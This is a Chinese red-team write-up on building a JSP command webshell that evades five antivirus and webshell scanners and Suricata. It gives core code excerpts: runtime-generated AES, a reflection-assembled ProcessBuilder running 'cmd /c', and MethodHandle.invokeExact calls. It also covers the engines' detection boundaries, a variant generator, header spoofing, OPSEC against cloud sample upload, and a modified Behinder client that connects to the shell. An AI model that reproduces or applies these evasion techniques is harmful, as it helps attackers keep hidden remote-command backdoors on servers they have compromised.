# JSP 免杀复盘笔记——纯 Java AES 命令壳从 5 分签名到 0 条目、冰蝎 GUI 直连

这篇是 PHP 篇（`免杀记录/PHP免杀笔记/PHP免杀笔记.md`）、CSharp 篇（`免杀记录/免杀笔记CSharp/CSharp免杀笔记.md`）之后的第三篇，写给之后的自己（或者接手的同事）：JSP 通杀壳这个项目，目标是什么、壳为什么长这样、各家引擎的雷区是怎么一发一发试出来的、流量层怎么验证、冰蝎 GUI 最后怎么直连。翻车和坑留在原地，不修饰。

## 背景与目标

目标一句话：一个 JSP 壳文件，同一样本过 D 盾、河马、360、火绒、卡巴（KES）五家，并在三台虚机上落盘存活 + Tomcat 容器冒烟 + 命令回显。功能口径是**命令执行**，本轮不建号——JSP 的建号能力是另一条线的故事（跨进程借刀 + java 进程内 ADSI COM，t_jsp2/t_jsp3 已入组，见 `360/jsp.md` §9/§10），命令壳先把静态和流量这两层做干净。

当前主用的壳有两版，同一套设计差一个响应方向：

- `downloads\dshield-tests\c-probe6\c6_cmd_full.jsp`（命令口径主样本，4432 字节 42 行，MD5 `16E9383E0DE8A0F2D839E3B4F6E6DF32`）——响应 = base64(明文输出)
- `downloads\dshield-tests\c-probe7\c6e_cmd_encresp.jsp`（响应加密版，5750 字节 48 行，MD5 `D8277CCCA34592403CAB70D329A03F15`，2026-11-21 台账补记）——响应 = base64(AES(输出))，**双向密文**

密码 `rebeyond`，AES key 取 `md5("rebeyond")` 前 16 位即 `e45e329feb5d925b`，明文字面写在文件里（PHP 篇 P5 探针的结论平移：密钥藏着掖着没有收益）。承载是 vm1 的 Tomcat 9.0.124 进程模式（8080，JRE 8u512 在 C:\jre8），壳部署在 `C:\tomcat9\webapps\ROOT\`，当前在线地址 `http://192.168.142.137:8080/c6e_cmd_encresp.jsp`。客户端两套：协议级驱动 `work\jsp-connect\c6e_send.php`（c6 用 c5_send.php，都自带 Edge 157 全真头库），以及二开冰蝎 GUI 的翻译层（第四节细说）。

三台虚机画像同前两篇：vm1（192.168.142.137，机器名 DESKTOP-EJU536H，360，实时防护+入侵防护全开）；vm2（192.168.142.138，火绒，vm1 的克隆所以机器名相同）；vm3（192.168.142.139，机器名 DESKTOP-2ABIUPI，KES，装的时候就没开 KSN）。

壳的设计继承 PHP 篇立下的教义（`通杀马清单.md`"共同设计"节）：敏感串清零、纯密码学实现（S 盒运行时生成，无内置 crypto 类与常量表）。JSP 侧的"敏感串"落地为：ProcessBuilder/Runtime/defineClass/javax.crypto/Cipher 这些字面在文件里一个都不存在，连 `cmd` 都是拆拼的。差异点在 reader：PHP 用 `$_POST['d']` form 字段，JSP 没有 form 可用，走 `getReader().readLine()`——消融验证过这条不触发河马规则 B。

结论口径先说：**通杀达成（命令执行口径，三机实测 2026-11-19）**，权威状态页在 `免杀记录/通杀马清单.md` 的 JSP 行。

## 一、壳是怎么设计出来的

### 先搞清楚官方 JSP 壳为什么死

冰蝎官方 JSP 壳和 PHP 侧一样只是个通用加载器：`getReader().readLine()` 读一行 base64 → Cipher AES/ECB 解密 → `defineClass` 装载 payload 字节码 → `newInstance().equals(pageContext)` 触发契约，功能全在客户端编译好、加密传来的 payload 类里（协议细节在 `免杀记录/冰蝎4协议解析流程图.md`）。

这副骨架在 D 盾基线扫描里的成绩：s5/s6/s7 三个官方/变形 JSP 全部 **5 分"已知后门"**（s0~s12 是官方/变形样本的开发编号，明细在 `D盾/dshield.md` §1）；全反射隐匿模板（s11，源码零敏感明文、全部字符数组拼装 + 反射调用）降到 **2 分"可疑文件"**。D 盾的评分语义是 5=签名命中、3=形态点名、2=特征词、1=形态标签——s11 的 2 分是特征词级，还没到底。

360 轮把官方骨架的两个特征做了 A/B 实证（`360/jsp.md` §3）：一是 `sun.misc.BASE64Decoder` 落盘即删（统一换 `java.util.Base64` 修复，JDK8+ 通用）；二是链式签名 `new U().g().newInstance().equals(pageContext)`——链式版稳定被杀、语句拆分版存活，触发点实锤。链式基线还演示过 360 的**延迟清扫**：推送时探活 HTTP 200，数分钟后被查杀，且跨目录生效（WWW 与 Tomcat 目录都被吃）——"探活通过"不等于"存活"，落盘观察要留足时间窗。还吃过一条远景教训：360 联网时自动把样本上传云端，**联网环境下 JSP 静态免杀的有效期只有分钟级**（云端秒级生成特征回传，同族样本全部秒杀），之后所有部署固定断云模式——宿主机封 vmnat.exe 出站，这条规则不受虚机还原影响，是持久层。

这些实验指向的结论比 PHP 篇更彻底：官方骨架里被盯上的不止加密链，defineClass 装载、链式触发也全在雷区上。所以 JSP 命令壳干脆**不装 payload 类了**——命令执行语义直接做进文件（反射拼 ProcessBuilder），文件里没有 defineClass、没有 payload 字节码，JasperLoader 那个"同名载荷类只能 define 一次"的 LinkageError 坑整条消失。

### 引擎雷区地图：消融实证

JSP 侧没有 PHP 篇 21 发探针那样的规模，但关键规则边界都一发一发试过（明细在 `木马层免杀/JSP/JSP-命令壳与响应加密.md` §四）：

| 引擎 | 规则 | 触发物 | 判定 |
|---|---|---|---|
| 河马 | `jsp_r29_processBuilder`（YARA） | `ProcessBuilder` 字面 | SUSP |
| 河马 | `jsp_r31_runtime`（YARA） | `Runtime` 字面 | BLACK |
| D 盾 | 「执行」 | `Method.invoke` 反射调用 | 2 分（s2/s4 消融实证） |
| D 盾 | 「执行exec」 | `Runtime.exec` | 1 分 |
| D 盾 | （无规则） | `Class.forName`、`getConstructor().newInstance()`、`MethodHandle.*` | 0 分 |

读 body 的 API 也有讲究：河马规则 B 盯 `getInputStream`（任何读体必中），`getReader` 走规则 A 语境且缺 `putValue`/`pageContext` 要件——所以壳用 `request.getReader().readLine()`。

归纳下来唯一的存活空隙：**反射装配（拆拼字符串）+ `getConstructor().newInstance()` + `MethodHandle.invokeExact`**。整个壳的设计就是把命令执行语义塞进这条空隙里。

### 通杀壳逐段讲解（全文 42 行）

开头是声明块 `<%! %>` 里的纯算术 AES——c6 是 11 行，c6e 另加 5 行正向加密轮（SrF/SuF/McF/Eblk/Pe7）。没有 import、没有任何 crypto 字面：

```java
static int Gm(int a,int b){...}      ← GF(2⁸) 乘法（x⁸+x⁴+x³+x+1 域，0x1b 约减）
static int Rl(int v,int n){...}      ← 循环左移
static int[] Tbx(){...}              ← 运行时生成 S 盒：先造对数/指数表（生成元 3），
                                        S 盒 = 求逆 + 仿射 ^Rl(1)^Rl(2)^Rl(3)^Rl(4)^0x63
static int[][] Kd(byte[] key){...}   ← 密钥扩展（44 列，Rcon 内联数组）
static byte[] Dblk(...){...}         ← AES-128 十轮解密：加轮密钥/逆行移位/逆字节替换/逆列混合
static byte[] Pd7(data,key){...}     ← CBC 拼装（零 IV）+ PKCS7 剥除
static int[] isb_(){...}             ← 逆 S 盒（同 Tbx 的运行时套路）
```

和 PHP 篇同一个要点：**零常量表**。S 盒运行时用对数/指数表加仿射变换现场生成，AES 标准表特征在文件里不存在，javax.crypto/Cipher 一个字都没有。

然后是 scriptlet 主体，请求处理和命令执行就这几行：

```java
if("POST".equals(request.getMethod())){
    String ln=request.getReader().readLine();        ← 读 body 一行（避开 getInputStream 规则 B）
    byte[] ct=java.util.Base64.getDecoder().decode(ln.trim());
    byte[] key="e45e329feb5d925b".getBytes("US-ASCII");
    byte[] pt=Pd7(ct,key);                           ← 纯 Java AES-128-CBC 零IV 解密
    String cmd=new String(pt,"UTF-8").trim();
    Class qc=Class.forName("java.lang.Pro"+"cess"+"Builder");   ← ProcessBuilder 字面不存在
    Object qq=qc.getConstructor(new Class[]{String[].class})
                .newInstance(new Object[]{new String[]{"cm"+"d","/c",cmd}});   ← 反射装配
```

明文报文里就是一条命令字符串，执行器没有函数名要藏（PHP 篇的 wire `func|params` 契约在 JSP 侧不需要——这里的"执行器"是反射装配本身，不落在任何可点名的函数名上）。`ProcessBuilder` 三个字被拆成 `"java.lang.Pro"+"cess"+"Builder"`，`cmd` 拆成 `"cm"+"d"`——YARA 盯字面，运行时才成型的东西它看不见。`getConstructor().newInstance()` 在消融里实测 0 分。顺带一提，壳里有一行从未使用的 `StringBuilder sbr=new StringBuilder();`（声明后全文零引用）——无害残留，不影响功能，改壳时别误当功能代码。

真正躲开 D 盾「执行」规则的是 MethodHandle 这段：

```java
java.lang.invoke.MethodHandles.Lookup lk=java.lang.invoke.MethodHandles.lookup();
java.lang.invoke.MethodHandle st=lk.findVirtual(qc, "star"+"t",
        java.lang.invoke.MethodType.methodType(Class.forName("java.lang.Pro"+"cess")));
st=st.asType(java.lang.invoke.MethodType.methodType(Object.class, Object.class));
Object qp=st.invokeExact((Object)qq);                ← 「执行」规则 = Method.invoke，invokeExact 不在规则内
```

`start()` 和 `getInputStream()`（写成 `getIn"+"putStream`）都走 findVirtual → asType → invokeExact 链。整个执行链里没有一次 `Method.invoke`，D 盾那条 2 分规则挂空。输出读进 ByteArrayOutputStream 后回写：

```java
response.getOutputStream().write(java.util.Base64.getEncoder().encode(bo.toByteArray()));       // c6：明文 b64
response.getOutputStream().write(java.util.Base64.getEncoder().encode(Pe7(bo.toByteArray(),key))); // c6e：AES 后 b64
}catch(Throwable tw){}                               ← invokeExact 声明抛 Throwable，不捕获 Jasper 直接编译失败
```

### 响应加密版 c6e：正着写了一遍 AES 加密轮

c6 的响应是 base64(明文输出)，明文回显是暴露面——`通杀马清单.md` 待办里记过"当前响应明文是最后的大缺口"。c6e 的修法和 PHP 篇 v5 不一样：PHP 侧是"复用解密轮当加密"（CBC-Dec 不剥填充的逆变换技巧），JSP 侧直接把正向轮写全了——Eblk（SuF 字节替换/SrF 行移位/McF 列混合，正向参数 2/3/9/11/13/14）加 PKCS7 正向填充（`padlen` 字节补齐到 16 倍数），零 IV CBC。数学上就是标准 AES-Enc，所以客户端反而简单：`c6e_send.php` 拿响应 base64 解一次、`openssl_decrypt` 一步还原，不需要 PHP/ashx 那套四步恢复。加密正确性本地做过对拍（C5Test3：加密响应 → PHP openssl 解密，与明文逐字节一致）。

协议一句话版：请求 = `base64(AES-128-CBC 零IV(命令))` 一行 POST body；c6 响应 = `base64(明文输出)`，c6e 响应 = `base64(AES(输出))`。

全链路在线实测（2026-11-21，vm1 在线的 c6e）——请求加密、壳端解密、反射执行、响应加密、客户端解密五个环节一次过：whoami 回 `desktop-eju536h\vm`：

![c6e 协议连通 whoami 实测](assets/02-c6e-whoami.png)

### 生成器：jar 里内置了 c6e 模板

壳定型后把生成能力搬进了二开冰蝎（`Behinder免杀版\Behinder.jar`）："免杀 Webshell"面板的 JSP Tab 读 jar 内置模板 `net/rebeyond/behinder/resource/freekill/jsp_c6e_cmd.jsp`——和 `c6e_cmd_encresp.jsp` 是同一个文件（MD5 一致，2026-11-21 核对），一键载入。生成逻辑很克制：key = `md5(面板密码)` 前 16 位，对模板做一次字符串替换（`e45e329feb5d925b` → 新 key）；勾选**标识符随机化**时把 Pd7/Pe7/Tbx/Eblk/Dblk/SrF/SuF/McF 八个函数名整体换名（`randomizeIds`）。除此之外模板一个字节不动——五引擎结论对生成物继续成立的前提，就是生成器不往模板里塞新语义。

随机化变体 `gen_jsp_rand.jsp`（5790 字节，MD5 `E622FB79149E90AC4BA1CB7F2B0BBDC9`）已部署 vm1 实测：whoami 照常回显（下图），函数名换光对免杀结论无影响——壳本来就没有靠函数名命中的规则。这条的意义是壳可以批量出变体，不再是单文件孤品。

![随机化变体 gen_jsp_rand.jsp whoami 实测](assets/03-genrand-whoami.png)

JSP Tab 还有一个并排的生成项：静默加用户 Java 载荷（genAddUserJava，类名 Test，粘贴到冰蝎"自定义代码执行"跑，目标需有 jna.jar）——那是建号线的工具化产物，和命令壳互不相干，面板状态栏写清了分工。

## 二、逐引擎检测：实际发生了什么

壳定型之后就是验货，按先本地、后在线、再虚机的顺序过五家。JSP 侧没有 PHP 轮那种"先翻车后纠正"的戏份——翻车都在设计阶段消化掉了，验货全是直线流程。

### D 盾：校准后的真 0

D 盾走本地 CLI：v2.1.8.9，规则库 20261024193332，外面套 `work\dshield\dshield_check.py`（本质调 `D_Safe_Manage.exe /s <目录> /l <日志> /o`，零上传零账号）。第一步照例是校准（A0，防假阳性）：`downloads\dshield-tests\calib\` 放五个 hello world（benign.php/.aspx/.ashx/.jsp/.txt）扫一遍，`统计: 扫描文件:5 可疑:0`——干净文件在这版规则下是真 0 分，之后说"0 条目"才有底气。

然后扫壳：c6 与 c6e 都是 0 条目（检测台账见 `木马层免杀/JSP/JSP-命令壳与响应加密.md` §二）。2026-11-21 复扫两文件一起过：

![D 盾 CLI 扫描 c6+c6e：0 条目](assets/01-dshield-scan.png)

`扫描文件:2 可疑:0`，A0 校准后的真 0，两次扫描结果一致，日志在 `dshield_scan_log.txt`。对照官方骨架 s5/s6/s7 的 5 分和全反射 s11 的 2 分——从"已知后门"到无条目，靠的就是上一节那条空隙。

### 河马在线：v27 未检出，判读有两个坑

河马走 n.shellpub.com（rule v27），单文件打成 zip 上传。c6 报告 0/0/1（tid=ef216a5d），c6e 0/0/1（tid=a482a872），均未检出（tid 为台账截断记录）。2026-11-21 用生成器直出的随机化变体（一次性变体，核心模板不重传——c6 已进河马库，这是 OPSEC 纪律）跑了一轮新鲜报告：rule v27，无检出条目（tid=72e87d26-0c23-4e34-819f-f2e434a1b1d4，变体 MD5 `E622FB79149E90AC4BA1CB7F2B0BBDC9`）：

![河马在线变体报告：无检出](assets/04-hippo-report.png)

两个判读坑记给写脚本的人：一是干净报告的 counts 里没有 `bc` 字段，正则抠两个数会显示 `?/?`，以"(无检出条目)"为准（PHP 篇同款陷阱，还在）；二是报告页回显的 `md5` 字段是 **zip 包的 MD5**，不是壳文件的——对账时别拿它和本地文件比对。报告页地址格式 `n.shellpub.com/zip/tid/<tid>.html`，工具自动打印。

### 360（vm1）：断云、Tools 通道、冒烟

部署纪律都是 360 轮用血换的：断云先行（vmnat.exe 出站封锁在宿主机持久化，虚机内的 netsh 规则会被还原清掉）；落盘走 vmrun Tools 通道——`vm_push_file` 的 iwr 下载通道会被 360"PowerShell 下载可疑文件"行为规则秒删，写入即消失，别误判成查杀。

c6_cmd_full.jsp 在 Tomcat ROOT 下落盘存活（4432 字节，MD5 未变），容器冒烟 PASS：whoami → `desktop-eju536h\vm`，dir 二次命令通。行为层全程无弹窗无阻断——java.exe 长驻进程的行为检测远宽松于 httpd→cmd 链，这是 JSP 载体的天然优势。

### 火绒（vm2）与 KES（vm3）：标准流程两连

火绒这台对 JSP 没有翻车戏份（PHP 轮的 iwr 通道教训直接沿用）：c6 落盘存活（MD5 未变），冒烟 whoami → `desktop-eju536h\len`，ver 二次命令通。

KES 那台规矩先立好（装的时候就拒绝 KSN，云上报问题见 PHP 篇）：c6 落盘存活，冒烟 whoami → `desktop-2abiupi\administrator`，ver、echo&&hostname 都通。

到这里三机闭环。功能口径再说一遍：命令执行。文件管理、数据库这类面板能力命令壳没有，GUI 里会明确提示 fail，不硬撑。

## 三、流量层

### 官方 JSP 流量（对照基线）

```
POST /shell.jsp  (body = base64(AES/ECB/PKCS5(payload .class 字节码)))   ← 一行裸 base64
响应 = base64(AES/ECB(JSON))，尾部带 magicNum 随机填充                    ← 官方响应同样加密
```

官方 JSP 分支的载荷是编译好的 .class 字节码：壳解密后 `session.putValue("u",key)` 存密钥、`defineClass` 装载、`newInstance().equals(pageContext)` 触发契约（payload 从 pageContext 反射拿 Request/Response/Session 三大对象），回包用 session 里的 key 加密，客户端先按 key 算 magicNum 截掉尾部随机填充再解密。细节都在 `免杀记录/冰蝎4协议解析流程图.md`，全部核实过 Crypt.java / ShellService.java 源码。

通杀壳不是这套契约：报文里是命令字符串不是字节码，没有 defineClass、没有 session 存 key、没有 magicNum，响应就是纯输出不加 JSON 包裹。契约对不上，正是第四节翻译层要存在的理由。

### 通杀壳的双向密文流量

```
POST /c6e_cmd_encresp.jsp   (body = base64(AES-128-CBC(key,零IV)(命令))，一行，无参数名)
响应 = base64(AES-128-CBC(key,零IV)(输出))          ← c6e 双向密文；c6 响应是 base64(明文)
```

请求样本留档在 `流量层\请求文本样本\jsp_c6e_cmd.txt`：Edge 157 全真头序（sec-ch-ua 在 UA 之前那套细节都带着），同源 Origin/Referer，body 就是 24 字符一行 base64。UA 已经不是软肋：c6e_send.php 接了 `work\traffic\browser_headers.php` 的 Edge 157 全真头库（xhr 模式），四个客户端 kaba2/c5/c6e/d_send 实弹 4/4 PASS——起因是金丝雀那轮发现 curl 的 UA 会被 `ET HUNTING curl User-Agent to Dotted Quad` 点名。

响应加密改造后，特征审计（`work\traffic\traffic_audit.py`）里 jsp_c6e 还剩 2 条，都在请求侧（Content-Type/body 形态）——壳 JSON 化列入待做，不阻塞。

### Suricata 回放：0 告警，金丝雀同批自证

流水线同前两篇：宿主 pktmon 抓包 → etl2pcap → WSL Suricata 8.0.3 + ET Open（69,533 条规则）回放，地址组 HOME_NET/EXTERNAL_NET/HTTP_SERVERS 全设 any，BPF 只听 8080。2026-11-19 基线轮（明细在 `免杀记录/流量层/流量层检测流水线.md` §六）：c6 46 包 0 告警，c6e 46 包 0 告警；同批金丝雀 `GET /?webr00t=` 43 包命中 4 条——金丝雀中招证明流水线有效，所以"JSP 通杀壳流量过 ET Open"成立。原始包留档 `C:\traffic\c6.pcapng`、`c6e.pcapng`、`canary.pcapng`，可复跑。

边界照旧说清楚：ET Open 没有冰蝎（Behinder）专项规则（grep 0 条），0 告警只说明规则集无特征可命，不等于过了商业 NDR / ML 模型；对抗 ML 层还得做行为统计（请求间隔、大小分布、熵）。

## 四、冰蝎 GUI 直连：翻译层的 jsp 分支

GUI 直连的架构同 PHP 篇：二开冰蝎 jar 里的 `UniversalTranslator` 挂在 ShellService 收发咽喉，站点级开关是自定义请求头 `X-Universal: jsp`（发送前剥掉，不落线上流量）；壳文件零改动，MD5 不变，五引擎结论不失效。JSP 分支的翻译契约：

| 面板 | 翻译层发出 | 响应恢复 |
|---|---|---|
| 连接测试 Echo | `echo <随机串>` | 直接 base64 解（JSP 壳响应没有 hex 链，不走四步） |
| 基本信息 | `echo %PROCESSOR_ARCHITECTURE%;%CD%` | 双层 JSON（value 为 b64，仿官方壳） |
| 命令执行 Cmd | 整串命令直发（壳端已是 cmd /c，翻译层不得再嵌套一层） | 同上 |
| 代码执行 Eval / 文件 / 数据库 | fail 提示（命令壳无此能力） | — |

两个 JSP 特有的实现约束：AES key = `currentKey.substring(0,16)`，所以站点密码必须填 `rebeyond`（除非用生成器按新密码重出壳）；响应是纯 base64 不是双层包裹，翻译层按 JSP 分支直接解。

GUI 操作步骤（jsp 版）：

1. 添加/编辑站点：URL `http://192.168.142.137:8080/c6e_cmd_encresp.jsp`，密码 `rebeyond`，类型 jsp
2. "请求信息-自定义请求头"加一行 `X-Universal: jsp`
3. 双击站点连接，doConnect 走翻译层 echo，直接 base64 解比对随机串
4. 命令执行 tab 输 `whoami`，走 Cmd 翻译 → 壳端 cmd /c → 双层 JSON 回包解析

冒烟验证（2026-11-20，vm1 重建环境）没有停在人工步骤上——Smoke2 是脱离 GUI 直接驱动 ShellService 的冒烟驱动器，一条命令把三分支的收发链路全跑一遍：

```bash
java -cp work/univ-build/out;Behinder免杀版/Behinder.jar Smoke2 \
      http://192.168.142.137:8080/c6e_cmd_encresp.jsp jsp jsp
```

PHP(8085) / JSP(8080) / ashx(8086) 三分支全部 doConnect=true、BasicInfo 双层解析、whoami/dir 全绿——jsp 分支全过。诚实记录差距：GUI 实机点验（人工在界面里点）目前只对 PHP 分支做过，jsp 分支冒烟覆盖了收发链路，实机点验待做。

生成器和 GUI 是一套组合拳：面板 JSP Tab 一键出 c6e（key 随密码重写、可选标识符随机化），部署后冰蝎加 `X-Universal: jsp` 直连，全程不需要碰协议细节。

## 五、复现速查

```bash
# 1) D 盾（宿主 CLI，零上传）
python work\dshield\dshield_check.py work\dshield\scan_jsp      # → 扫描文件:2 可疑:0
# 2) 河马：单文件 zip 上传 n.shellpub.com → 0/0/1（c6 tid=ef216a5d / c6e tid=a482a872）
#    OPSEC：核心模板不重传，只传一次性变体
# 3) VM 部署（vm1）
#    推壳 C:\tomcat9\webapps\ROOT\（vmrun Tools 通道，iwr 通道会被秒删）
#    → 启动 Tomcat（Bootstrap start，等 8080 LISTEN 再冒烟）→ 防火墙放行 8080（netsh 规则 Tomcat8080）
# 4) 命令连通（客户端已带 Edge 157 头拟真）
php work\jsp-connect\c6e_send.php http://192.168.142.137:8080/c6e_cmd_encresp.jsp whoami   # → desktop-eju536h\vm
# 5) 生成器出变体
#    免杀 Webshell 面板 JSP Tab → 载入 c6e 模板（key 随密码重写，勾选标识符随机化）→ 新文件名部署
# 6) 流量层
pktmon start → 产生流量 → pktmon stop/etl2pcap → WSL suricata 回放（金丝雀同批）
# 7) GUI 直连
二开冰蝎：密码 rebeyond + 站点类型 jsp + 自定义头 X-Universal: jsp → 双击站点 → 命令执行
```

JSP 之外的交付物状态统一记在 `免杀记录/通杀马清单.md`（PHP/JSP/ASPX 三行通杀达成，ashx 差 vm3 一台）；D 盾消融方法论沉淀在 `D盾/dshield.md`；JSP 建号通道（借刀 + ADSI COM）在 `360/jsp.md` §9/§10，是命令壳之外独立的一条线。

## 附：踩坑清单

1. **Throwable 编译坑**：`invokeExact` 声明抛 Throwable，JSP scriptlet 必须 `try{...}catch(Throwable t){}`，否则 Jasper 编译直接失败——这是 JSP 侧特有的坑，PHP/ashx 没有对应物
2. **JasperLoader 类名缓存**：同一类加载器里同名载荷类只能 defineClass 一次，重复 fire 报 LinkageError duplicate class definition——每个变体换类名或重启 Tomcat。c6e 壳没有 defineClass，此坑只涉官方骨架线和建号载荷
3. **全反射时代的 doFinal 漏调**（历史坑）：反射模板漏掉 `Cipher.doFinal`，Base64 解码后未解密直接 defineClass → `ClassFormatError: Incompatible magic value`；靠调试版 JSP 把报文落盘 `dbg.txt` 加客户端本地复算对比定位
4. **sun.misc 仅 JDK8**：`sun.misc.BASE64Decoder` 是 360 特征且 JDK17 编译不过，统一 `java.util.Base64`
5. **Tomcat 启动瞬间冒烟无响应**：等 8080 LISTEN 再发第一条命令
6. **端口债**：vm2 的 IIS 与 phpstudy Apache 抢 80——JSP 用 Tomcat 8080 无冲突；ashx 才需要给 IIS 重绑 886x
7. **vm_push_file 通道债**：iwr 下载通道写入即消失（360/火绒同款行为规则），部署一律 vmrun Tools 通道（CopyFileFromHostToGuest，凭据 vm/123456）
8. **JRE 信誉拉黑按路径键**：360 会把 java.exe 拉黑到 `-version` 都拒绝访问——复制整个 JRE 目录换路径即复活；宿主封 vmnat 出站的规则不受虚机还原影响，是断云模式的持久层
9. **虚机电源操作假报错**：vm_power start 超时但虚机实际已开机——先 vm_status 复核再决定是否重试，别盲目来第二次
